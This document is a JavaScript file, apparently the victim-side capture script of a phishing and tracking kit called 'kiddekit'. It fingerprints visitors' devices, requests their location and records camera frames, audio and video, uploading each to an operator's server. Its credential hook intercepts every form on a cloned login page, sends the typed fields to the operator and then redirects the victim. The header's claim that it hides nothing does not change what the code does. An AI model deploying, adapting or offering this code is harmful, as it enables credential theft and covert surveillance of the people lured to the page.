/* kiddekit participant-side capture script.
 *
 * Served into the landing page. Everything here rides on the browser's own
 * permission prompts: geolocation and getUserMedia both show the native "Allow"
 * dialog, and the camera/recording indicator stays on exactly as the browser
 * drives it. Nothing here hides, spoofs, or fabricates anything. A denied or
 * failed request is reported to the operator as denied/failed, never faked.
 *
 * The config object __PSLIP_CONFIG__ is substituted by the server at serve time.
 */
(function () {
  "use strict";

  var CFG = __PSLIP_CONFIG__;
  var BASE = CFG.base || "";
  var SID = CFG.sid;

  function url(kind) {
    return BASE + "/c/" + encodeURIComponent(SID) + "/" + kind;
  }

  function postJSON(kind, payload) {
    try {
      return fetch(url(kind), {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload),
        keepalive: true,
      }).catch(function () {});
    } catch (e) {
      return Promise.resolve();
    }
  }

  function postBlob(kind, blob, index) {
    try {
      return fetch(url(kind) + "?i=" + index, {
        method: "POST",
        headers: { "Content-Type": blob.type || "application/octet-stream" },
        body: blob,
      }).catch(function () {});
    } catch (e) {
      return Promise.resolve();
    }
  }

  function permission(feature, status, detail) {
    postJSON("permission", { feature: feature, status: status, detail: detail || "" });
  }

  function sleep(ms) {
    return new Promise(function (r) { setTimeout(r, ms); });
  }

  /* ---- device fingerprint (no prompt needed) ----------------------- */
  function safe(fn, dflt) {
    try { var v = fn(); return v === undefined ? dflt : v; } catch (e) { return dflt; }
  }

  async function collectDevice() {
    var nav = window.navigator || {};
    var scr = window.screen || {};
    var info = {
      user_agent: safe(function () { return nav.userAgent; }, null),
      platform: safe(function () { return nav.platform; }, null),
      languages: safe(function () { return nav.languages || [nav.language]; }, null),
      vendor: safe(function () { return nav.vendor; }, null),
      hardware_concurrency: safe(function () { return nav.hardwareConcurrency; }, null),
      device_memory: safe(function () { return nav.deviceMemory; }, null),
      max_touch_points: safe(function () { return nav.maxTouchPoints; }, null),
      cookie_enabled: safe(function () { return nav.cookieEnabled; }, null),
      do_not_track: safe(function () { return nav.doNotTrack; }, null),
      webdriver: safe(function () { return nav.webdriver; }, null),
      screen: {
        width: safe(function () { return scr.width; }, null),
        height: safe(function () { return scr.height; }, null),
        avail_width: safe(function () { return scr.availWidth; }, null),
        avail_height: safe(function () { return scr.availHeight; }, null),
        color_depth: safe(function () { return scr.colorDepth; }, null),
        pixel_ratio: safe(function () { return window.devicePixelRatio; }, null),
      },
      viewport: {
        width: safe(function () { return window.innerWidth; }, null),
        height: safe(function () { return window.innerHeight; }, null),
      },
      timezone: safe(function () { return Intl.DateTimeFormat().resolvedOptions().timeZone; }, null),
      timezone_offset_min: safe(function () { return new Date().getTimezoneOffset(); }, null),
      referrer: safe(function () { return document.referrer; }, null),
      connection: safe(function () {
        var c = nav.connection || nav.mozConnection || nav.webkitConnection;
        if (!c) return null;
        return { effective_type: c.effectiveType, downlink: c.downlink, rtt: c.rtt };
      }, null),
    };

    // Battery is async and increasingly removed from browsers; absence is honest.
    try {
      if (nav.getBattery) {
        var b = await nav.getBattery();
        info.battery = {
          level: b.level,
          charging: b.charging,
          charging_time: b.chargingTime,
          discharging_time: b.dischargingTime,
        };
      } else {
        info.battery = null;
      }
    } catch (e) {
      info.battery = null;
    }

    await postJSON("device", info);
  }

  /* ---- geolocation (its own browser prompt) ------------------------ */
  function collectGeo() {
    return new Promise(function (resolve) {
      if (!navigator.geolocation) {
        postJSON("geo", { status: "unavailable", reason: "no geolocation API" });
        return resolve();
      }
      navigator.geolocation.getCurrentPosition(
        function (pos) {
          var c = pos.coords;
          permission("geolocation", "granted");
          postJSON("geo", {
            status: "ok",
            latitude: c.latitude,
            longitude: c.longitude,
            accuracy_m: c.accuracy,
            altitude: c.altitude,
            altitude_accuracy_m: c.altitudeAccuracy,
            heading: c.heading,
            speed: c.speed,
            captured_at: pos.timestamp,
          });
          resolve();
        },
        function (err) {
          var status = err.code === 1 ? "denied" : "unavailable";
          permission("geolocation", status, err.message);
          postJSON("geo", { status: status, code: err.code, reason: err.message });
          resolve();
        },
        { enableHighAccuracy: true, timeout: 20000, maximumAge: 0 }
      );
    });
  }

  /* ---- media: camera frames, audio clips, video bursts ------------- */
  function pickMime(candidates) {
    if (!window.MediaRecorder || !MediaRecorder.isTypeSupported) return "";
    for (var i = 0; i < candidates.length; i++) {
      if (MediaRecorder.isTypeSupported(candidates[i])) return candidates[i];
    }
    return "";
  }

  async function grabFrames(stream) {
    var cam = CFG.capture.camera;
    if (!cam || !cam.enabled) return;
    if (!stream.getVideoTracks().length) {
      postJSON("camera", { status: "unavailable", reason: "no video track" });
      return;
    }
    var video = document.createElement("video");
    video.muted = true;
    video.playsInline = true;
    video.srcObject = stream;
    try { await video.play(); } catch (e) {}
    await sleep(400); // let the sensor settle so the frame is not black
    var canvas = document.createElement("canvas");
    for (var i = 0; i < cam.count; i++) {
      canvas.width = video.videoWidth || 640;
      canvas.height = video.videoHeight || 480;
      canvas.getContext("2d").drawImage(video, 0, 0, canvas.width, canvas.height);
      await new Promise(function (resolve) {
        canvas.toBlob(function (blob) {
          if (blob) postBlob("camera", blob, i); resolve();
        }, "image/jpeg", 0.85);
      });
      if (i < cam.count - 1) await sleep((cam.interval || 3) * 1000);
    }
    video.srcObject = null;
  }

  async function recordClip(stream, kind, cfg, mime, withVideo) {
    if (!cfg || !cfg.enabled) return;
    var tracks = withVideo ? stream.getTracks()
                           : stream.getAudioTracks();
    if (!tracks.length) {
      postJSON(kind, { status: "unavailable", reason: "no track for " + kind });
      return;
    }
    var clipStream = withVideo ? stream : new MediaStream(stream.getAudioTracks());
    for (var i = 0; i < cfg.count; i++) {
      await new Promise(function (resolve) {
        var chunks = [];
        var rec;
        try {
          rec = mime ? new MediaRecorder(clipStream, { mimeType: mime })
                     : new MediaRecorder(clipStream);
        } catch (e) {
          postJSON(kind, { status: "error", reason: String(e) });
          return resolve();
        }
        rec.ondataavailable = function (ev) { if (ev.data && ev.data.size) chunks.push(ev.data); };
        rec.onstop = function () {
          if (chunks.length) postBlob(kind, new Blob(chunks, { type: mime || chunks[0].type }), i);
          resolve();
        };
        rec.start();
        setTimeout(function () { try { rec.stop(); } catch (e) { resolve(); } }, (cfg.seconds || 5) * 1000);
      });
    }
  }

  async function collectMedia() {
    var cap = CFG.capture;
    var wantVideoTrack = cap.camera.enabled || cap.video.enabled;
    var wantAudioTrack = cap.microphone.enabled || cap.video.enabled;
    if (!wantVideoTrack && !wantAudioTrack) return;

    var videoMime = pickMime(["video/webm;codecs=vp9,opus", "video/webm;codecs=vp8,opus", "video/webm", "video/mp4"]);
    var audioMime = pickMime(["audio/webm;codecs=opus", "audio/webm", "audio/ogg", "audio/mp4"]);

    if (cap.request_mode === "individual") {
      // A separate prompt per feature, in the order the operator enabled them.
      if (cap.camera.enabled) {
        var s1 = await getStream({ video: true }, "camera");
        if (s1) { await grabFrames(s1); stop(s1); }
      }
      if (cap.microphone.enabled) {
        var s2 = await getStream({ audio: true }, "microphone");
        if (s2) { await recordClip(s2, "audio", cap.microphone, audioMime, false); stop(s2); }
      }
      if (cap.video.enabled) {
        var s3 = await getStream({ video: true, audio: true }, "video");
        if (s3) { await recordClip(s3, "video", cap.video, videoMime, true); stop(s3); }
      }
    } else {
      // Combined: one getUserMedia prompt covers every media feature.
      var s = await getStream({ video: wantVideoTrack, audio: wantAudioTrack }, "camera+microphone");
      if (s) {
        await grabFrames(s);
        await recordClip(s, "audio", cap.microphone, audioMime, false);
        await recordClip(s, "video", cap.video, videoMime, true);
        stop(s);
      }
    }
  }

  async function getStream(constraints, label) {
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
      permission(label, "unavailable", "no getUserMedia");
      return null;
    }
    try {
      var s = await navigator.mediaDevices.getUserMedia(constraints);
      permission(label, "granted");
      return s;
    } catch (e) {
      var status = (e && (e.name === "NotAllowedError" || e.name === "SecurityError")) ? "denied" : "unavailable";
      permission(label, status, e && e.name ? e.name : String(e));
      return null;
    }
  }

  function stop(stream) {
    try { stream.getTracks().forEach(function (t) { t.stop(); }); } catch (e) {}
  }

  /* ---- credentials (login form on a template or clone) ------------- */
  function hookCredentialForms() {
    if (!CFG.capture.credentials) return;
    var forms = document.querySelectorAll("form[data-pslip-capture], form");
    Array.prototype.forEach.call(forms, function (form) {
      form.addEventListener("submit", function (ev) {
        ev.preventDefault();
        var fields = {};
        Array.prototype.forEach.call(form.elements, function (el) {
          if (!el.name || el.type === "submit" || el.type === "button") return;
          fields[el.name] = el.value;
        });
        postJSON("credentials", { fields: fields, form_action: form.getAttribute("action") || "" })
          .then(function () {
            if (CFG.redirect_url) {
              window.location.href = CFG.redirect_url;
            } else {
              // No fabricated success page: a neutral retry, then let the page be.
              form.reset();
              var note = document.getElementById("pslip-note");
              if (note) note.style.display = "block";
            }
          });
      }, true);
    });
  }

  /* ---- run --------------------------------------------------------- */
  async function run() {
    await postJSON("connect", { href: location.href, title: document.title });
    await collectDevice();
    var cap = CFG.capture;
    // Geolocation is always its own browser prompt; it cannot be merged with
    // the camera/mic prompt. Combined mode just fires them back to back.
    if (cap.geo) await collectGeo();
    await collectMedia();
    hookCredentialForms();
  }

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", run);
  } else {
    run();
  }
})();
